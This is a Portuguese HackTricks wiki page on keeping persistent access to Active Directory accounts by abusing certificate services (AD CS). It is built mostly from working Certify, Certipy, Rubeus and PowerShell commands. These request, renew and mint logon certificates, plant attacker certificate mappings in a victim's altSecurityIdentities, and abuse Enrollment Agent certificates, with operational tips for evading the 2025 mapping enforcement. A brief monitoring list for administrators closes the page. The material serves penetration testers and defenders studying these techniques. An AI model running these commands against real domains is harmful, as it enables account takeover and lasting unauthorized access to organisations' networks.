# <span class="translation-source-anchor" id="ad-cs-account-persistence"></span>Persistência de conta do AD CS

{{#include ../../../banners/hacktricks-training.md}}

**Este é um breve resumo dos capítulos sobre persistência de contas da excelente pesquisa de [https://specterops.io/assets/resources/Certified_Pre-Owned.pdf](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)**<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="understanding-active-user-credential-theft-with-certificates--persist1"></span>Entendendo o roubo de credenciais de usuários ativos com certificados – PERSIST1

Em um cenário no qual um usuário pode solicitar um certificado que permite a autenticação no domínio, um invasor tem a oportunidade de solicitar e roubar esse certificado para manter a persistência na rede. Por padrão, o modelo `User` no Active Directory permite essas solicitações, embora às vezes possa estar desabilitado.<sup>[[3]](#references)[[7]](#references)</sup>

Com [Certify](https://github.com/GhostPack/Certify) ou [Certipy](https://github.com/ly4k/Certipy), você pode pesquisar modelos habilitados que permitem autenticação de cliente e, em seguida, solicitar um deles:

```bash
# Enumerate client-auth capable templates
Certify.exe find /clientauth

# Newer Certify 2.0 syntax with filtering to enabled client-auth templates
Certify.exe enum-templates --filter-enabled --filter-client-auth --hide-admins

# Request a user cert from an Enterprise CA (current user context)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User

# Using Certipy (RPC/DCOM/WebEnrollment supported). Saves a PFX by default
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' -template 'User' -out user.pfx
```

O poder de um certificado está na capacidade de autenticar como o usuário a quem pertence, independentemente de alterações na senha, desde que o certificado permaneça válido.

Você pode converter PEM em PFX e usá-lo para obter um TGT:

```bash
# Convert PEM returned by Certify to PFX
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx

# Use certificate for PKINIT and inject the TGT
Rubeus.exe asktgt /user:john /certificate:C:\Temp\cert.pfx /password:CertPass! /ptt

# Or with Certipy
certipy auth -pfx user.pfx -dc-ip 10.0.0.10
```

> Observação: combinado com outras técnicas (consulte as seções THEFT), a autenticação baseada em certificados permite acesso persistente sem tocar no LSASS e até mesmo em contextos sem privilégios elevados.

## <span class="translation-source-anchor" id="gaining-machine-persistence-with-certificates---persist2"></span>Obtendo persistência de máquina com certificados - PERSIST2

Se um invasor tiver privilégios elevados em um host, poderá inscrever a conta de máquina do sistema comprometido para obter um certificado usando o modelo padrão `Machine`. A autenticação como máquina habilita o S4U2Self para serviços locais e pode proporcionar persistência duradoura no host:<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Request a machine certificate as SYSTEM
Certify.exe request /ca:dc.theshire.local\theshire-DC-CA /template:Machine /machine

# Authenticate as the machine using the issued PFX
Rubeus.exe asktgt /user:HOSTNAME$ /certificate:C:\Temp\host.pfx /password:Passw0rd! /ptt
```

## <span class="translation-source-anchor" id="extending-persistence-through-certificate-renewal---persist3"></span>Estendendo a persistência por meio da renovação de certificados - PERSIST3

Abusar dos períodos de validade e renovação dos modelos de certificado permite que um invasor mantenha o acesso a longo prazo. Se você tiver um certificado emitido anteriormente e sua chave privada, poderá renová-lo antes do vencimento para obter uma credencial nova e de longa duração, sem deixar artefatos adicionais de solicitação associados ao principal original.<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Renewal with Certipy (works with RPC/DCOM/WebEnrollment)
# Provide the existing PFX and target the same CA/template when possible
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
            -template 'User' -pfx user_old.pfx -renew -out user_renewed.pfx

# Native Windows renewal with certreq
# (use the serial/thumbprint of the cert to renew; reusekeys preserves the keypair)
certreq -enroll -user -cert <SerialOrID> renew [reusekeys]
```

> Dica operacional: monitore a validade dos arquivos PFX em posse do invasor e renove-os com antecedência. A renovação também pode fazer com que os certificados atualizados incluam a extensão moderna de mapeamento SID, mantendo-os utilizáveis segundo regras mais rígidas de mapeamento dos DCs (consulte a próxima seção).

## <span class="translation-source-anchor" id="planting-explicit-certificate-mappings-altsecurityidentities--persist4"></span>Implantando mapeamentos explícitos de certificados (altSecurityIdentities) – PERSIST4

Se você puder gravar no atributo `altSecurityIdentities` de uma conta-alvo, poderá mapear explicitamente um certificado controlado pelo invasor para essa conta. Isso persiste mesmo após alterações de senha e, quando são usados formatos de mapeamento forte, continua funcionando sob as regras modernas de imposição dos DCs.<sup>[[2]](#references)</sup>

Fluxo geral:

1. Obtenha ou emita um certificado de autenticação de cliente sob seu controle (por exemplo, inscreva-se no modelo `User` como você mesmo).
2. Extraia do certificado um identificador forte (Issuer+Serial, SKI ou SHA1-PublicKey).
3. Adicione um mapeamento explícito ao `altSecurityIdentities` do principal vítima usando esse identificador.
4. Autentique-se com seu certificado; o DC o mapeará para a vítima por meio do mapeamento explícito.

Exemplo (PowerShell) usando um mapeamento forte Issuer+Serial:

```powershell
# Example values - reverse the issuer DN and serial as required by AD mapping format
$Issuer  = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SerialR = '1200000000AC11000000002B' # reversed byte order of the serial
$Map     = "X509:<I>$Issuer<SR>$SerialR"

# Add mapping to victim. Requires rights to write altSecurityIdentities on the object
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

Em seguida, autentique-se com seu PFX. O Certipy obterá um TGT diretamente:

```bash
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10

# If PKINIT is unavailable on the DC, reuse the same persisted cert via Schannel/LDAPS
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell
```

### <span class="translation-source-anchor" id="building-strong-altsecurityidentities-mappings"></span>Criando mapeamentos fortes de `altSecurityIdentities`

Na prática, os mapeamentos **Emissor+Número de série** e **SKI** são os formatos fortes mais fáceis de criar a partir de um certificado em posse do atacante. Isso é importante após **11 de fevereiro de 2025**, quando os controladores de domínio passam a usar **Aplicação integral** por padrão e os mapeamentos fracos deixam de ser confiáveis.<sup>[[1]](#references)</sup>

```bash
# Extract issuer, serial and SKI from a cert/PFX
openssl pkcs12 -in attacker_user.pfx -clcerts -nokeys -out attacker_user.crt
openssl x509 -in attacker_user.crt -noout -issuer -serial -ext subjectKeyIdentifier
```

```powershell
# Example strong SKI mapping for a user or computer object
$Map = 'X509:<SKI>9C4D7E8A1B2C3D4E5F60718293A4B5C6D7E8F901'
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
# Set-ADComputer -Identity 'WS01$' -Add @{altSecurityIdentities=$Map}
```

Observações
- Use apenas tipos de mapeamento fortes: `X509IssuerSerialNumber`, `X509SKI` ou `X509SHA1PublicKey`. Os formatos fracos (Assunto/Emissor, apenas Assunto, e-mail RFC822) foram descontinuados e podem ser bloqueados pela política do controlador de domínio.
- O mapeamento funciona tanto em objetos de **usuário** quanto de **computador** , portanto, o acesso de gravação a `altSecurityIdentities` de uma conta de computador é suficiente para persistir como essa máquina.
- A cadeia de certificados deve chegar a uma raiz confiável para o controlador de domínio. As ACs corporativas no NTAuth geralmente são confiáveis; alguns ambientes também confiam em ACs públicas.
- A autenticação Schannel continua sendo útil para persistência mesmo quando o PKINIT falha porque o controlador de domínio não tem o EKU Smart Card Logon ou retorna `KDC_ERR_PADATA_TYPE_NOSUPP`.

#### <span class="translation-source-anchor" id="2025-issuersid-explicit-mappings"></span>Mapeamentos explícitos `Issuer/SID` a partir de 2025

Nos controladores de domínio **Windows Server 2022+** com a atualização de segurança de **9 de setembro de 2025** , a Microsoft adicionou outro formato de mapeamento explícito forte, atraente para persistência porque continua válido após a reemissão de certificados pela mesma AC:<sup>[[6]](#references)</sup>

```powershell
# Same issuer formatting rules as Issuer+Serial
$Issuer = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SID    = 'S-1-5-21-1111111111-2222222222-3333333333-1105'
$Map    = "X509:<I>$Issuer<SID>$SID"
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

Na prática, isso difere dos formatos fortes mais antigos:
- `Issuer+Serial` fixa **um certificado exato**.
- `SKI` / `SHA1-PUKEY` fixam **um par de chaves**.
- `Issuer/SID` fixa a **AC emissora + SID de destino**, portanto, certificados renovados ou reemitidos pela mesma AC continuam funcionando sem regravar `altSecurityIdentities`.

Requisitos e ressalvas
- O certificado apresentado para o logon deve conter o SID da conta de destino na extensão de segurança SID.
- Esse formato não é útil para certificados do tipo `ESC9` / `ESC16` que omitem a extensão SID; nesses casos, use `Issuer+Serial`, `SKI` ou `SHA1-PUKEY`.

Para saber mais sobre mapeamentos explícitos fracos e caminhos de ataque, consulte:


{{#ref}}
domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="enrollment-agent-as-persistence--persist5"></span>Agente de inscrição como persistência – PERSIST5

Se você obtiver um certificado válido de Agente de Solicitação de Certificado/Agente de Inscrição, poderá emitir novos certificados aptos para logon em nome de usuários à vontade e manter o PFX do agente offline como token de persistência. Fluxo de abuso:<sup>[[7]](#references)</sup>

```bash
# Request an Enrollment Agent cert (requires template rights)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:"Certificate Request Agent"

# Mint a user cert on behalf of another principal using the agent PFX
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User \
                   /onbehalfof:CORP\\victim /enrollcert:C:\Temp\agent.pfx /enrollcertpw:AgentPfxPass

# Or with Certipy
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
           -template 'User' -on-behalf-of 'CORP/victim' -pfx agent.pfx -out victim_onbo.pfx
```

Para remover essa persistência, é necessário revogar o certificado do agente ou as permissões do modelo.

Observações operacionais
- As versões modernas do `Certipy` são compatíveis com `-on-behalf-of` e `-renew`, permitindo que um atacante com um PFX de Agente de Inscrição em mãos emita e renove posteriormente certificados finais sem precisar voltar a interagir com a conta de destino original.<sup>[[4]](#references)</sup>
- Se não for possível obter um TGT baseado em PKINIT, o certificado resultante emitido em nome de outra pessoa ainda poderá ser usado para autenticação Schannel com `certipy auth -pfx victim_onbo.pfx -dc-ip 10.0.0.10 -ldap-shell`.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="using-persisted-certificates-when-pkinit-fails"></span>Usar certificados persistidos quando o PKINIT falha

Se o DC não tiver um certificado compatível com o início de sessão por cartão inteligente, a autenticação por certificado via PKINIT pode falhar com `KDC_ERR_PADATA_TYPE_NOSUPP`. Isso **não** elimina o mecanismo de persistência: muitas vezes, o mesmo PFX continua utilizável para acesso LDAP autenticado via Schannel.<sup>[[5]](#references)</sup>

```bash
# LDAPS / Schannel shell as the mapped principal
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell

# LDAP StartTLS fallback if 636 is filtered but 389/TLS is reachable
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell -ldap-scheme ldap -ldap-port 389
```

Isso é especialmente útil após PERSIST4/PERSIST5, pois você pode continuar operando a partir do Linux/macOS e encadear outras ações de persistência no diretório, como inserir [credenciais shadow](../acl-persistence-abuse/shadow-credentials.md) ou editar atributos de delegação graváveis.

## <span class="translation-source-anchor" id="2025-strong-certificate-mapping-enforcement-impact-on-persistence"></span>Aplicação do mapeamento forte de certificados em 2025: impacto na persistência

A Microsoft KB5014754 introduziu a aplicação do mapeamento forte de certificados nos controladores de domínio. Desde **11 de fevereiro de 2025**, os DCs usam por padrão a **aplicação total** para mapeamentos fracos/ambíguos e, a partir da atualização de segurança de **9 de setembro de 2025** , os DCs corrigidos deixaram de oferecer suporte à antiga alternativa do modo de compatibilidade.<sup>[[1]](#references)</sup> Implicações práticas:

- Certificados anteriores a 2022 sem a extensão de mapeamento SID podem falhar no mapeamento implícito quando os DCs estão em Aplicação total. Os atacantes podem manter o acesso renovando os certificados por meio do AD CS (para obter a extensão SID) ou inserindo um mapeamento explícito forte em `altSecurityIdentities` (PERSIST4).
- Os mapeamentos explícitos que usam formatos fortes (`Issuer+Serial`, `SKI`, `SHA1-PUKEY` e, em DCs modernos, `Issuer/SID`) continuam funcionando. Os formatos fracos (Issuer/Subject, apenas Subject, RFC822) podem ser bloqueados e devem ser evitados para persistência.
- Se os mapeamentos fracos ainda parecerem funcionar, suponha que você encontrou um DC sem correção ou configurado de outra forma, em vez de considerar isso um caminho confiável de persistência a longo prazo.
- Caminhos de emissão no estilo `ESC9` / `ESC16` que suprimem a extensão SID tornam `Issuer/SID` inutilizável; assim, mapeamentos fortes alternativos ou a renovação por meio de um modelo normal passam a ser opções práticas de persistência.

Os administradores devem monitorar e gerar alertas sobre:
- Alterações em `altSecurityIdentities` e emissões/renovações de certificados de Agente de Inscrição e de Usuário.
- Logs de emissão da CA referentes a solicitações em nome de terceiros e padrões de renovação incomuns.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Suporte da Microsoft – KB5014754: Alterações na autenticação baseada em certificados em controladores de domínio do Windows](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [2] [SpecterOps – Técnica de abuso ADCS ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [3] [Wiki do GhostPack/Certify – Técnicas de persistência de contas](https://github.com/GhostPack/Certify/wiki/2-%E2%80%90-Account-Persistence-Techniques)
- [4] [Wiki do Certipy – Referência de comandos](https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference)
- [5] [Almond Offensive Security – Autenticação com certificados quando o PKINIT não é compatível](https://offsec.almond.consulting/authenticating-with-certificates-when-pkinit-is-not-supported.html)
- [6] [Microsoft Community Hub – Apresentação de um novo Issuer/SID AltSecID](https://techcommunity.microsoft.com/blog/publicsectorblog/introducing-a-new-issuersid-altsecid/4454231)
- [7] [SpecterOps – Certified Pre-Owned: Abusando dos Serviços de Certificados do Active Directory](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)

{{#include ../../../banners/hacktricks-training.md}}
